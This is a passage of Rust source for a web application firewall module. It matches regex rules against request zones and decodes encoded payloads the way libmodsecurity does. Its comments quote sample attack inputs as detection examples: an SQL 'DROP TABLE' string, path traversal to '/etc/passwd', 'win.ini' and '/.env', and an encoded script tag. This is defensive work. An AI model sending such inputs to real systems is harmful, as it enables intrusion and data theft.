// =========================================================
// modules/waf.rs — EasyWAF
// WAF inspection module.
//
// For every proxied request this module:
//   1. Looks up the WAF policy assigned to the site.
//   2. Loads all enabled rules for that policy from the DB.
//   3. Matches each rule's regex against the configured zone
//      (URL, ARGS, BODY, HEADERS, or ALL of the above).
//   4. Instant-blocks on action='block' rules.
//   5. Accumulates scores; blocks when total >= score_threshold.
//
// rule_engine modes:
//   Off          — skip all checks, always Pass
//   DetectionOnly — run checks but Alert instead of Drop
//   On           — full enforcement, Drop when threshold exceeded
//
// The regex crate uses a safe automata engine — no ReDoS risk.
//
// Patterns are compiled once and cached on the module (see
// compiled_pattern), not per request: the rule set is read
// from the DB on every request, and compiling ~100 patterns
// per request dominated the cost of matching them.
// =========================================================

use crate::modules::{Detection, Findings, RuleHit, InspectionModule, ModuleDecision, RequestContext};
use crate::modules::targets::{parse_zone, read_conditions, transforms_from_column, Parts, Target};
use crate::modules::transforms::{parse_list, Transform};
use async_trait::async_trait;
use axum::http::StatusCode;
use regex::Regex;
use sqlx::SqlitePool;
use std::collections::HashMap;
use std::sync::{Arc, RwLock};

// ─── WafModule ───────────────────────────────────────────

/// Pipeline module that evaluates WAF rules for every request.
pub struct WafModule {
    db: SqlitePool,
    /// Compiled patterns, keyed by the pattern source text.
    ///
    /// `None` marks a pattern that failed to compile, so a broken rule is
    /// reported once instead of on every request. Keying by the pattern rather
    /// than the rule id means an edited rule compiles its new pattern on next
    /// use with no explicit invalidation. The key space is admin-controlled
    /// (rules come from the GUI, never from request data), so it stays small.
    regex_cache: RwLock<HashMap<String, Option<Arc<Regex>>>>,
    /// Each site's policy, rules and exclusions, as of one configuration
    /// generation. Read once per change instead of three queries per request —
    /// which, at 138 rules, was 95% of what inspection cost.
    sites: super::generation::PerSite<SiteSnapshot>,
}

impl WafModule {
    /// Create a WafModule backed by the given connection pool.
    pub fn new(db: SqlitePool) -> Self {
        Self {
            db,
            regex_cache: RwLock::new(HashMap::new()),
            sites: super::generation::PerSite::new(),
        }
    }

    /// Return the compiled regex for a rule's pattern, compiling on first use.
    ///
    /// Returns None when the pattern is invalid; that outcome is cached too, so
    /// an unusable rule costs one failed compile and one log line for the life
    /// of the process rather than one per request.
    ///
    /// Two requests can race and compile the same pattern twice — harmless,
    /// since both produce the same value and the second insert simply wins. No
    /// lock is held across an await point.
    fn compiled_pattern(&self, rule_id: i64, pattern: &str) -> Option<Arc<Regex>> {
        // Fast path — already compiled, or already known to be invalid.
        if let Ok(cache) = self.regex_cache.read()
            && let Some(entry) = cache.get(pattern)
        {
            return entry.clone();
        }

        // Slow path — compile once and remember the outcome either way.
        let compiled = match Regex::new(pattern) {
            Ok(re) => Some(Arc::new(re)),
            Err(e) => {
                tracing::warn!(
                    rule_id,
                    pattern,
                    "WAF rule has invalid regex, skipping: {}",
                    e
                );
                None
            }
        };

        if let Ok(mut cache) = self.regex_cache.write() {
            cache.insert(pattern.to_string(), compiled.clone());
        }
        compiled
    }

    /// Whether every condition of a rule holds for this request: its own zone
    /// and pattern, then each further one, stopping at the first that does not.
    /// A negated condition holds when its pattern matches nothing. A rule with
    /// a pattern that does not compile holds nowhere.
    fn holds(&self, rule: &RuleRow, whole: &Whole, parts: &Parts) -> bool {
        let first = (&rule.targets, &rule.pattern, rule.negate, &rule.chain);
        let mut res = Vec::with_capacity(1 + rule.and.len());
        for (targets, pattern, negate, chain) in std::iter::once(first)
            .chain(rule.and.iter().map(|c| (&c.targets, &c.pattern, c.negate, &c.chain)))
        {
            let (Some(targets), Some(re)) = (targets, self.compiled_pattern(rule.id, pattern)) else {
                return false;
            };
            res.push((targets.as_slice(), re, negate, chain.as_slice()));
        }
        let list: Vec<(&[Target], &Regex, bool, &[Transform])> =
            res.iter().map(|(t, re, n, c)| (*t, re.as_ref(), *n, *c)).collect();
        all_hold(&list, whole, parts)
    }

    /// This site's configuration, from the cache unless it has changed.
    ///
    /// The generation is read **before** the rows. A write landing between the
    /// two files rows newer than the number they are stored under, which is
    /// harmless: the next check sees the newer number and reads again. Reading
    /// in the other order could file rows from before a write under the number
    /// from after it, and serve them until the configuration next changed.
    async fn snapshot(&self, site_id: i64) -> Arc<SiteSnapshot> {
        let generation = super::generation::current(&self.db).await;
        if let Some(cached) = self.sites.get(generation, site_id) {
            return cached;
        }

        let policy = get_site_policy(&self.db, site_id).await;
        let rules = match &policy {
            Some(p) => get_rules(&self.db, p.id).await,
            None    => Vec::new(),
        };
        let exclusions = match &policy {
            Some(p) => get_exclusions(&self.db, p.id).await,
            None    => Vec::new(),
        };

        self.sites.put(generation, site_id, SiteSnapshot { policy, rules, exclusions })
    }
}

// ─── Internal DB row types ───────────────────────────────

/// A policy's settings, as the cached site snapshot holds them.
struct PolicyInfo {
    id:                  i64,
    rule_engine:         String,
    score_threshold:     i64,
    challenge_threshold: i64,
}

/// Severity of a WAF decision before the rule_engine mode is applied.
enum Level {
    Challenge,
    Block,
}

/// A single WAF rule loaded from the DB.
struct RuleRow {
    id:      i64,
    /// The catalogue number, when the rule came from a rule set. Custom rules
    /// have none, which is why it is optional rather than defaulted to zero.
    external_id: Option<i64>,
    name:    String,
    zone:    String,
    /// What the zone reads, parsed once when the policy is loaded. `None` for a
    /// zone or a decoding this version does not know, which is never run.
    targets: Option<Vec<Target>>,
    pattern: String,
    /// Whether the first condition holds when the pattern matches nothing.
    negate:  bool,
    /// The decodings the first condition's values are matched after.
    chain:   Vec<Transform>,
    /// The conditions after the first, all of which must hold too.
    and:     Vec<RuleCondition>,
    score:   i64,
    action:  String,
}

/// A rule's further condition, its zone parsed as the rule's is.
struct RuleCondition {
    targets: Option<Vec<Target>>,
    pattern: String,
    negate:  bool,
    chain:   Vec<Transform>,
}

/// Everything inspection needs to know about one site, read together so the
/// three always describe the same moment.
struct SiteSnapshot {
    policy:     Option<PolicyInfo>,
    rules:      Vec<RuleRow>,
    exclusions: Vec<Exclusion>,
}

// ─── InspectionModule impl ───────────────────────────────

#[async_trait]
impl InspectionModule for WafModule {
    fn name(&self) -> &'static str { "waf" }

    /// Evaluate all enabled rules for this request's policy.
    /// Returns Drop or Challenge when the policy enforces and a threshold is
    /// reached, Alert when rules matched and the request is let through —
    /// under the thresholds, or in DetectionOnly — and Pass when nothing did.
    async fn inspect(&self, ctx: &RequestContext) -> ModuleDecision {
        // Step 1 — this site's policy, rules and exclusions, from the cache.
        let snap = self.snapshot(ctx.site_id).await;
        let policy = match &snap.policy {
            Some(p) => p,
            None    => return ModuleDecision::Pass, // no policy, skip WAF
        };

        // Step 2 — honour the rule_engine mode.
        if policy.rule_engine == "Off" {
            return ModuleDecision::Pass;
        }

        // Step 3 — enabled rules.
        let rules = &snap.rules;
        if rules.is_empty() {
            return ModuleDecision::Pass;
        }

        // Step 3b — which of those this site does not apply.
        //
        // Loaded rather than filtered in SQL because the decision needs the
        // request path, and because a skipped rule is worth logging: a rule
        // that silently does not run is the kind of thing that is discovered
        // during an incident rather than before one.
        let exclusions = &snap.exclusions;
        // The path an exclusion is matched against: the one the backend will
        // be sent, not the one as typed. See `path_as_forwarded`.
        let forwarded_path = path_as_forwarded(&ctx.path);

        // Step 4 — the request as the rules read it: the five whole-text
        // zones, built now, and the parts the targeted zones read, built when
        // a rule first asks for one. See `Whole` and `targets::Parts`.
        let plain = inflated(&ctx.headers, &ctx.body);
        let plain_body: &[u8] = plain.as_deref().unwrap_or(&ctx.body);
        let whole = Whole::of(ctx, plain_body);
        let parts = Parts::new(ctx, plain_body);
        // Step 5 — evaluate each rule in order.
        let mut total_score: i64 = 0;
        let mut challenge_reason: Option<String> = None;
        // Every rule that matched, in the order it did, so the traffic record
        // can say what produced the score rather than only what it came to.
        let mut hits: Vec<RuleHit> = Vec::new();

        for rule in rules.iter() {
            // A rule this site excludes never runs, and never scores. Checked
            // before matching so the cost of an exclusion is one string
            // comparison rather than a regex.
            if let Some(ex) = exclusions.iter().find(|e| e.silences(rule, &forwarded_path, ctx.client_ip)) {
                tracing::debug!(
                    rule = %rule.name,
                    site = %ctx.site_name,
                    path = %ctx.path,
                    prefix = %ex.path_prefix,
                    "WAF rule skipped: excluded for this site"
                );
                continue;
            }

            // Every condition, each compiled on first use and cached. A rule
            // with a zone this version cannot read was reported when the
            // policy was loaded, and holds nowhere.
            if !self.holds(rule, &whole, &parts) {
                continue;
            }

            tracing::debug!(
                rule    = %rule.name,
                zone    = %rule.zone,
                score   = rule.score,
                action  = %rule.action,
                "WAF rule matched"
            );

            hits.push(RuleHit {
                id:    rule.external_id,
                name:  rule.name.clone(),
                // An instant-block rule carries its own weight rather than a
                // score, so it is reported at the threshold it forced.
                score: if rule.action == "block" { policy.score_threshold } else { rule.score },
            });

            match rule.action.as_str() {
                // Instant block regardless of score — block always wins, so
                // we can decide right here.
                "block" => {
                    let score = policy.score_threshold;
                    return decide(
                        policy,
                        Level::Block,
                        format!("WAF block rule matched: {}", rule.name),
                        Findings { score, hits, detection: None, offence: false },
                    );
                }
                // Direct challenge request — remember it but keep scanning, so
                // a later block rule can still take precedence.
                "challenge" => {
                    if challenge_reason.is_none() {
                        challenge_reason =
                            Some(format!("WAF challenge rule matched: {}", rule.name));
                    }
                }
                // Default "score" — accumulate.
                _ => { total_score += rule.score; }
            }
        }

        // Step 6 — apply thresholds. Block takes precedence over challenge.
        if total_score >= policy.score_threshold {
            return decide(
                policy,
                Level::Block,
                format!("WAF score {} ≥ block threshold {}", total_score, policy.score_threshold),
                Findings { score: total_score, hits, detection: None, offence: false },
            );
        }

        if let Some(reason) = challenge_reason {
            return decide(policy, Level::Challenge, reason,
                          Findings { score: total_score, hits, detection: None, offence: false });
        }

        if policy.challenge_threshold > 0 && total_score >= policy.challenge_threshold {
            return decide(
                policy,
                Level::Challenge,
                format!("WAF score {} ≥ challenge threshold {}", total_score, policy.challenge_threshold),
                Findings { score: total_score, hits, detection: None, offence: false },
            );
        }

        // Rules matched, and the request is allowed anyway — it stayed under
        // every threshold. That is still worth recording: reconnaissance lives
        // here, and so does the request that scores 9 against a threshold of
        // 10. Passing silently threw all of it away, in every mode, which is
        // why a policy could be quietly one point from blocking real traffic
        // with nothing to show for it.
        if !hits.is_empty() {
            return ModuleDecision::Alert {
                reason: format!(
                    "WAF score {} below block threshold {}",
                    total_score, policy.score_threshold
                ),
                findings: Findings {
                    score: total_score,
                    hits,
                    detection: Some(Detection::Observed),
                    offence: false,
                },
            };
        }

        ModuleDecision::Pass
    }
}

// ─── The whole-text zones ───────────────────────────────

/// The five zones a rule has always read, each a few forms of one block of
/// text.
///
/// Each zone is a small list of candidate strings — raw, then decoded —
/// matched independently rather than concatenated. Concatenating would need a
/// separator character, and a separator is exactly the kind of thing a rule
/// can accidentally match: an earlier version joined forms with '\n' and a
/// CRLF-detection rule matched that '\n' on any request carrying a
/// percent-encoded header, having nothing to do with anything the client sent.
/// See zone_text.
pub(crate) struct Whole {
    url:     Vec<String>,
    args:    Vec<String>,
    body:    Vec<String>,
    headers: Vec<String>,
}

impl Whole {
    pub(crate) fn of(ctx: &RequestContext, plain_body: &[u8]) -> Self {
        // Joined with '?', as a URL is. Concatenating them directly made the
        // path run into the query — "/admin?c=1" became "/adminc=1" — so a rule
        // anchored to the end of a path never matched when a query was present,
        // and the join could manufacture a string appearing in neither half.
        let raw_url = match ctx.query.as_deref() {
            Some(q) if !q.is_empty() => format!("{}?{}", ctx.path, q),
            _                        => ctx.path.clone(),
        };
        let mut url = zone_text(&raw_url, true);
        // And the path as a backend will read it. A rule anchored to the path
        // root is otherwise walked past by writing the path another way —
        // `//.env`, `/a/b/../../.env` — which this proxy or the server behind
        // it turns back into `/.env`. See `normalised_paths`.
        for path in normalised_paths(&ctx.path) {
            let whole = match ctx.query.as_deref() {
                Some(q) if !q.is_empty() => format!("{path}?{q}"),
                _                        => path,
            };
            for form in zone_text(&whole, true) {
                push_unique(&mut url, form);
            }
        }
        // A body sent compressed is read as what it holds — `plain_body` is
        // inflated. Matched as it arrived, it is a run of bytes no pattern
        // recognises, while a backend that inflates request bodies — Express
        // does unless told not to — receives the payload whole.
        Whole {
            url,
            args: zone_text(ctx.query.as_deref().unwrap_or(""), true),
            body: zone_text(&String::from_utf8_lossy(plain_body), true),
            // Every header value, whatever bytes it holds. A value is not
            // required to be ASCII, and one that is not is still forwarded:
            // read strictly, a single stray byte would take the whole value out
            // of inspection while the backend received all of it.
            headers: zone_text(
                &ctx.headers
                    .values()
                    .map(|v| String::from_utf8_lossy(v.as_bytes()))
                    .collect::<Vec<_>>()
                    .join(" "),
                false,
            ),
        }
    }
}

/// Whether each of a rule's conditions holds, in order. A `MATCHED`
/// condition reads the values the one before it matched, after that one's
/// decodings and its own; negated, it holds when one of them does not match,
/// and either way passes on the values it kept to a `MATCHED` after it.
pub(crate) fn all_hold(conds: &[(&[Target], &Regex, bool, &[Transform])], whole: &Whole, parts: &Parts) -> bool {
    let mut matched: Option<Vec<String>> = None;
    for (i, (targets, re, negate, chain)) in conds.iter().enumerate() {
        let passes_on = conds.get(i + 1).is_some_and(|c| c.0 == [Target::Matched]);
        if *targets == [Target::Matched] {
            let Some(before) = matched.take() else { return false };
            let own: Vec<Transform> = chain.iter().copied().filter(|t| *t != Transform::Parsed).collect();
            let kept: Vec<String> = before.iter()
                .flat_map(|v| crate::modules::transforms::apply_all(&own, v))
                .filter(|v| re.is_match(v) != *negate)
                .collect();
            if kept.is_empty() {
                return false;
            }
            matched = Some(kept);
        } else if passes_on {
            // A negated condition matched nothing, so has nothing to pass on.
            if *negate {
                return false;
            }
            let hits = matching(targets, whole, parts, re, chain);
            if hits.is_empty() {
                return false;
            }
            matched = Some(hits);
        } else if reads(targets, whole, parts, re, chain) == *negate {
            return false;
        }
    }
    true
}

/// The forms of the values `targets` reads that `re` matches, after `chain`.
fn matching(targets: &[Target], whole: &Whole, parts: &Parts, re: &Regex, chain: &[Transform]) -> Vec<String> {
    let except: Vec<Target> = targets.iter().filter(|t| matches!(t, Target::Except(_))).cloned().collect();
    let parsed = chain.first() == Some(&Transform::Parsed);
    targets.iter()
        .filter(|t| !matches!(t, Target::Except(_)))
        .flat_map(|t| {
            let forms = forms_of(t, &except, parsed, whole, parts);
            if chain.is_empty() {
                forms
            } else {
                parts.decoded(t, &except, chain, || forms).to_vec()
            }
        })
        .filter(|f| re.is_match(f))
        .collect()
}

/// Every form `target` is read in, less `except`, for decoding further; with
/// `parsed`, each value once as it was parsed, and a whole text as it arrived.
fn forms_of(target: &Target, except: &[Target], parsed: bool, whole: &Whole, parts: &Parts) -> Vec<String> {
    let all = |forms: &Vec<String>| if parsed { forms.iter().take(1).cloned().collect() } else { forms.clone() };
    match target {
        Target::Url     => all(&whole.url),
        Target::Args    => all(&whole.args),
        Target::Body    => all(&whole.body),
        Target::Headers => all(&whole.headers),
        Target::Any     => [&whole.url, &whole.args, &whole.body, &whole.headers].into_iter().flat_map(all).collect(),
        other => {
            let out = std::cell::RefCell::new(Vec::new());
            parts.any(other, except, parsed, &|f| {
                out.borrow_mut().push(f.to_string());
                false
            });
            out.into_inner()
        }
    }
}

/// Whether a rule reading `targets` matches this request: its pattern matches
/// one form of one value of one part it reads — never a concatenation. `ANY`
/// is every form of the four other whole-text zones. With a `chain` of
/// decodings, each form is matched with them applied, and not as it is.
pub(crate) fn reads(targets: &[Target], whole: &Whole, parts: &Parts, re: &Regex, chain: &[Transform]) -> bool {
    let except: Vec<Target> = targets.iter().filter(|t| matches!(t, Target::Except(_))).cloned().collect();
    let mut read = targets.iter().filter(|t| !matches!(t, Target::Except(_)));
    if !chain.is_empty() {
        let parsed = chain.first() == Some(&Transform::Parsed);
        return read.any(|t| {
            parts.decoded(t, &except, chain, || forms_of(t, &except, parsed, whole, parts))
                .iter().any(|f| re.is_match(f))
        });
    }
    let any_of = |forms: &[String]| forms.iter().any(|f| re.is_match(f));
    read.any(|t| match t {
        Target::Url     => any_of(&whole.url),
        Target::Args    => any_of(&whole.args),
        Target::Body    => any_of(&whole.body),
        Target::Headers => any_of(&whole.headers),
        Target::Any     => any_of(&whole.url) || any_of(&whole.args)
                           || any_of(&whole.body) || any_of(&whole.headers),
        other           => parts.any(other, &except, false, &|f| re.is_match(f)),
    })
}

// ─── Zone text ───────────────────────────────────────────

/// Build the candidate forms a rule is matched against: the request text as
/// received, and its percent-decoded equivalents.
///
/// Attack payloads arrive percent-encoded far more often than not — a browser
/// encodes the spaces in `DROP TABLE users` without being asked — and matching
/// the raw text alone meant every pattern containing `\s` missed them: the same
/// payload that blocked instantly in a request body sailed through in a query
/// string.
///
/// The forms are matched independently by the caller rather than concatenated
/// into one string. Concatenation needs a separator, and a separator is
/// exactly the kind of text a rule can accidentally match — a CRLF-detection
/// rule would match a '\n' joining two forms, on a request that contained no
/// newline at all. Returning the forms separately makes that whole class of
/// bug impossible rather than relocating it to a different separator.
///
/// The raw form is kept alongside the decoded ones rather than replaced.
/// Several rules deliberately look for the encoding itself — `%252e%252e`,
/// `%00`, the double-URL-encoding protocol rule — so decoding in place would
/// trade one blind spot for another. Decoding runs twice so double-encoded
/// payloads reduce to plain text as well.
///
/// Beyond percent-encoding, CRS rules declare the escapes they expect to have
/// been undone — `t:htmlEntityDecode`, `t:jsDecode`, `t:cssDecode` — and their
/// patterns are written against the result. Those transformations are applied
/// in chains, in the two orders CRS itself uses, adding one form each. They run
/// only when the percent-decoded text contains an escape character to act on,
/// so ordinary traffic pays one scan.
///
/// `plus_is_space` suits query strings and form bodies, where `+` encodes a
/// space. It is wrong for a path, where `+` is a literal character.
///
/// A single-element result costs only the scan for `%` — this runs per
/// request, on up to the inspection limit of each body — when the text carries
/// no encoding.
pub(crate) fn zone_text(raw: &str, plus_is_space: bool) -> Vec<String> {
    let has_pct  = raw.contains('%');
    let has_plus = plus_is_space && raw.contains('+');
    // One pass for the characters the decoders below act on. Text carrying
    // none of them — which is most text — costs this scan and one allocation.
    let has_esc  = raw.as_bytes().iter().any(|b| matches!(b, b'&' | b'\\' | 0));
    let has_path = raw.contains("//") || raw.contains("/.");

    if !has_pct && !has_plus && !has_esc && !has_path {
        return vec![raw.to_string()];
    }

    let mut forms = vec![raw.to_string()];

    // '+' means space in a query string, and must be substituted before
    // percent-decoding rather than after, or "%2B" would become a space too.
    let base = if has_plus { raw.replace('+', " ") } else { raw.to_string() };
    push_unique(&mut forms, base.clone());

    let once = percent_decode(&base);
    push_unique(&mut forms, once.clone());
    push_unique(&mut forms, percent_decode(&once));

    // The chains start from percent-decoded text, not from the text as
    // received: an escape is routinely encoded on the way in, and
    // `%26lt%3Bscript%26gt%3B` is `&lt;script&gt;` is `<script>`. Gating on
    // the raw text alone missed every payload that arrived through a browser's
    // own encoding, which is most of them.
    //
    // `urlDecodeUni` differs from `percent_decode` only over `%uHHHH`, so the
    // form already decoded above is reused unless the text carries one.
    let uni = if has_pct && base.to_ascii_lowercase().contains("%u") {
        url_decode_uni(&base)
    } else {
        once.clone()
    };

    // urlDecodeUni is a transformation in its own right, and rules declare it
    // on its own: `%uFF1C` has to become a form whether or not any escape
    // survives for the chains below to work on.
    push_unique(&mut forms, uni.clone());

    // A path written to be read around: `/etc/./passwd`, `/etc//passwd`,
    // `..\..\windows\win.ini`. CRS's file-access rules declare
    // t:normalizePathWin after decoding and match the result, so each decoded
    // form that has something to normalise is also read normalised.
    // normalizePath is the same without the backslashes, and this form
    // serves rules declaring it too.
    for decoded in [once.clone(), uni.clone()] {
        if decoded.contains('\\') || decoded.contains("//") || decoded.contains("/.") {
            push_unique(&mut forms, normalize_path_win(&decoded));
        }
    }

    // The transformation chains CRS declares, in its own order.
    if uni.as_bytes().iter().any(|b| matches!(b, b'&' | b'\\' | 0)) {
        // 941xxx, the XSS sets:
        //   t:urlDecodeUni,t:htmlEntityDecode,t:jsDecode,t:cssDecode,t:removeNulls
        push_unique(
            &mut forms,
            remove_nulls(&css_decode(&js_decode(&html_entity_decode(&uni)))),
        );

        // 944150 and the rest of the Log4Shell family:
        //   t:urlDecodeUni,t:jsDecode,t:htmlEntityDecode
        // The order matters: an entity that decodes to a backslash is an
        // escape to the first chain and plain text to this one.
        //
        // Order has one consequence worth knowing: jsDecode reads `\3c` as an
        // octal escape and consumes it before cssDecode ever sees it, so a CSS
        // escape beginning with an octal digit does not survive the first
        // chain. libmodsecurity does exactly the same thing, and the rules were
        // written against that, so this follows it rather than improving on it.
        push_unique(&mut forms, html_entity_decode(&js_decode(&uni)));
    }

    forms
}

/// The ways a backend may read this path that differ from how it was written.
///
/// Two things happen to a path between the client and the application. This
/// proxy builds the upstream request by parsing a URL, which resolves `.` and
/// `..` segments and turns `\` into `/`. And most servers then merge repeated
/// slashes. So `/a/b/../../.env` and `//.env` both arrive as `/.env`, and a
/// rule anchored to the path root has to be shown that form or it never sees
/// the request it was written for.
///
/// Worked out from the path as written and as percent-decoded once, since
/// `%2e%2e` and `%2f` are resolved by one server or another too. Empty for the
/// ordinary path, which is already what a backend reads — so ordinary traffic
/// pays for the check and nothing else.
pub(crate) fn normalised_paths(path: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for written in [path.to_string(), percent_decode(path)] {
        // In both orders: a server that merges slashes before resolving `..`
        // reads `/a//../x` as `/x`, and one that resolves first as `/a/x`.
        for read in [
            merge_slashes(&path_as_forwarded(&written)),
            merge_slashes(&path_as_forwarded(&merge_slashes(&written))),
        ] {
            if read != path && !out.contains(&read) {
                out.push(read);
            }
        }
    }
    out
}

/// libmodsecurity's normalizePathWin: backslashes made slashes, runs of
/// slashes made one, `.` segments dropped and each `..` taking the segment
/// before it with it. A `..` with nothing before it to take is kept, as it
/// is there: `../../etc/passwd` stays what it is.
pub(crate) fn normalize_path_win(text: &str) -> String {
    normalize_path(&text.replace('\\', "/"))
}

/// libmodsecurity's normalizePath: normalizePathWin with backslashes left as
/// they are.
pub(crate) fn normalize_path(text: &str) -> String {
    let absolute = text.starts_with('/');
    let trailing = text.ends_with('/') || text.ends_with("/.") || text.ends_with("/..");
    let mut kept: Vec<&str> = Vec::new();
    for segment in text.split('/') {
        match segment {
            "" | "." => {}
            ".." if kept.last().is_some_and(|s| *s != "..") => { kept.pop(); }
            ".." if absolute => {}
            other => kept.push(other),
        }
    }
    let mut out = kept.join("/");
    if absolute {
        out.insert(0, '/');
    }
    if trailing && !out.ends_with('/') {
        out.push('/');
    }
    out
}

/// A path with each run of slashes made one.
fn merge_slashes(path: &str) -> String {
    let mut out = String::with_capacity(path.len());
    for c in path.chars() {
        if c != '/' || !out.ends_with('/') {
            out.push(c);
        }
    }
    out
}

/// How much of a compressed body is inflated for the rules to read.
///
/// The same number of bytes as are read from an uncompressed one: the limit is
/// on what is inspected, and a body is inspected as what it holds. It also
/// bounds what a body made to expand without end can cost.
fn inflate_limit() -> u64 {
    crate::proxy::inspection_limit() as u64
}

/// The start of a body as it reads once inflated, when its `Content-Encoding`
/// says it is gzip or deflate. `None` for a body sent as it is, in an encoding
/// this cannot read, or that does not inflate at all.
///
/// The body in hand is only its start, so the stream usually ends early. What
/// was inflated up to that point is kept: it is the start of the payload, which
/// is what the rules read of any body.
fn inflated(headers: &axum::http::HeaderMap, body: &[u8]) -> Option<Vec<u8>> {
    use std::io::Read;

    let encoding = headers
        .get(axum::http::header::CONTENT_ENCODING)
        .map(|v| String::from_utf8_lossy(v.as_bytes()).trim().to_ascii_lowercase())?;
    let limit = inflate_limit();
    let mut plain = Vec::new();
    // An error part-way is the stream ending early, or not being what the
    // header said. Either way what was read before it stands.
    let _ = match encoding.as_str() {
        "gzip" | "x-gzip" => flate2::read::MultiGzDecoder::new(body).take(limit).read_to_end(&mut plain),
        // "deflate" is zlib-wrapped by the standard and raw in practice: some
        // clients send one and some the other, and servers accept both.
        "deflate" => {
            let wrapped = flate2::read::ZlibDecoder::new(body).take(limit).read_to_end(&mut plain);
            if plain.is_empty() {
                flate2::read::DeflateDecoder::new(body).take(limit).read_to_end(&mut plain)
            } else {
                wrapped
            }
        }
        _ => return None,
    };
    (!plain.is_empty()).then_some(plain)
}

/// Add a form unless an identical one is already present.
///
/// The chains converge on the same text as the percent-decoded forms far more
/// often than not — most requests carry one kind of encoding, not four — and a
/// duplicate form costs a full pass of every rule in the policy.
fn push_unique(forms: &mut Vec<String>, form: String) {
    if !forms.iter().any(|f| f == &form) {
        forms.push(form);
    }
}

/// Percent-decode one string: byte by byte, then read as UTF-8 with anything
/// invalid replaced by U+FFFD.
///
/// Lossy rather than strict. A strict decode fails outright when the decoded
/// bytes are not valid UTF-8, so one such escape anywhere in a field (`%FF`,
/// `%C0`) would leave the whole field undecoded — and every rule needing the
/// decoded text would miss the attack beside it, while the application behind
/// EasyWAF decodes the rest of the field regardless and receives it. A lossy
/// decode keeps every ASCII character of a payload visible whatever else the
/// field contains, and decodes valid input exactly.
pub(crate) fn percent_decode(s: &str) -> String {
    String::from_utf8_lossy(&urlencoding::decode_binary(s.as_bytes())).into_owned()
}

// ─── Decoders ────────────────────────────────────────────

// The escapes CRS rules are written to see through.
//
// A CRS rule declares the transformations it assumes and its pattern is
// written against the *result*, so matching that pattern against the text as
// received catches the literal payload and misses every escaped variant.
// `scripts/modsec2easywaf.py` refuses such rules rather than shipping
// protection the encoding it names walks straight through — 36 of them,
// including all three Log4Shell rules.
//
// These follow **libmodsecurity's** implementations, not the language
// standards they are named after, because the patterns were written and
// tested against its behaviour, quirks included: HTML entities truncate to one
// byte, only five names are recognised, and a semicolon is optional. Decoding
// "correctly" here would mean decoding differently from the engine the rules
// come from.
//
// Each works on bytes and returns text: an escape can name a byte that is not
// valid UTF-8 on its own, and a lossy conversion keeps the ASCII around it
// visible — the same reasoning as `percent_decode`.
//
// Where libmodsecurity is stricter than these are — accepting only `\u`, never
// `\U` — the looser reading is deliberate. An extra form can only add a match,
// never remove one, so the cost of being wrong is a false positive that shows
// up in the Traffic Monitor, rather than a silent hole.

/// The value of `digits` read as hexadecimal, or None unless every byte is a
/// hex digit.
fn hex_value(digits: &[u8]) -> Option<u32> {
    let mut value: u32 = 0;
    for d in digits {
        value = value * 16 + (*d as char).to_digit(16)?;
    }
    Some(value)
}

/// One byte from a 16-bit escape.
///
/// The full-width block `FF01`–`FF5E` folds onto ASCII, which is what makes
/// `＜` the `<` an XSS rule is looking for rather than an unrelated byte.
/// Everything else keeps its low byte, as libmodsecurity does.
fn fold_wide(code: u32) -> u8 {
    // The best fit ModSecurity's code page 20127 map gives the guillemets
    // and the typographic quotes, which an XSS or SQL payload uses as angle
    // brackets and quotes.
    match code {
        0x00AB | 0x2039 => return b'<',
        0x00BB | 0x203A => return b'>',
        0x2018 | 0x2019 => return b'\'',
        0x201C | 0x201D => return b'"',
        _ => {}
    }
    if code & 0xFF00 == 0xFF00 {
        ((code & 0xFF) as u8).wrapping_add(0x20)
    } else {
        (code & 0xFF) as u8
    }
}

/// `urlDecodeUni`: percent-decoding that also understands `%uHHHH`.
///
/// That form is IIS's rather than the URL standard's, and CRS still decodes it
/// because the servers behind a WAF still accept it.
pub(crate) fn url_decode_uni(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;

    while i < b.len() {
        if b[i] == b'%' {
            if i + 6 <= b.len()
                && b[i + 1] | 0x20 == b'u'
                && let Some(code) = hex_value(&b[i + 2..i + 6])
            {
                out.push(fold_wide(code));
                i += 6;
                continue;
            }
            if i + 3 <= b.len()
                && let Some(code) = hex_value(&b[i + 1..i + 3])
            {
                out.push(code as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }

    String::from_utf8_lossy(&out).into_owned()
}

/// `htmlEntityDecode`: `&lt;`, `&#60;`, `&#x3c;` — and nothing else.
pub(crate) fn html_entity_decode(s: &str) -> String {
    if !s.contains('&') {
        return s.to_string();
    }

    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;

    while i < b.len() {
        if b[i] == b'&'
            && let Some((byte, used)) = entity_at(&b[i + 1..])
        {
            out.push(byte);
            i += 1 + used;
            continue;
        }
        out.push(b[i]);
        i += 1;
    }

    String::from_utf8_lossy(&out).into_owned()
}

/// One entity after its `&`: the byte it stands for, and how much it used.
///
/// Returns None for anything else, so `&dollar;` and a bare `&` between query
/// parameters are left exactly as they are — which is also what libmodsecurity
/// does, and what the rules were written against.
fn entity_at(rest: &[u8]) -> Option<(u8, usize)> {
    if rest.first() == Some(&b'#') {
        let (radix, start) = match rest.get(1) {
            Some(c) if c | 0x20 == b'x' => (16, 2),
            _                           => (10, 1),
        };

        let mut value: u32 = 0;
        let mut i = start;
        while let Some(d) = rest.get(i).and_then(|c| (*c as char).to_digit(radix)) {
            // Saturating, because the digits come from a client: `&#99999…`
            // must truncate like any other value, not panic in a debug build.
            value = value.saturating_mul(radix).saturating_add(d);
            i += 1;
        }
        if i == start {
            return None;
        }

        // The semicolon is optional, to libmodsecurity as to a browser.
        if rest.get(i) == Some(&b';') {
            i += 1;
        }
        // Truncated to one byte: `&#256;` is a NUL, and a rule written against
        // libmodsecurity expects exactly that.
        return Some(((value & 0xFF) as u8, i));
    }

    for (name, byte) in [
        (&b"quot"[..], b'"'),
        (&b"amp"[..],  b'&'),
        (&b"lt"[..],   b'<'),
        (&b"gt"[..],   b'>'),
        (&b"nbsp"[..], 0xA0u8),
    ] {
        if rest.len() >= name.len() && rest[..name.len()].eq_ignore_ascii_case(name) {
            let mut used = name.len();
            if rest.get(used) == Some(&b';') {
                used += 1;
            }
            return Some((byte, used));
        }
    }

    None
}

/// `jsDecode`: the escapes a JavaScript string literal may carry.
pub(crate) fn js_decode(s: &str) -> String {
    if !s.contains('\\') {
        return s.to_string();
    }

    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;

    while i < b.len() {
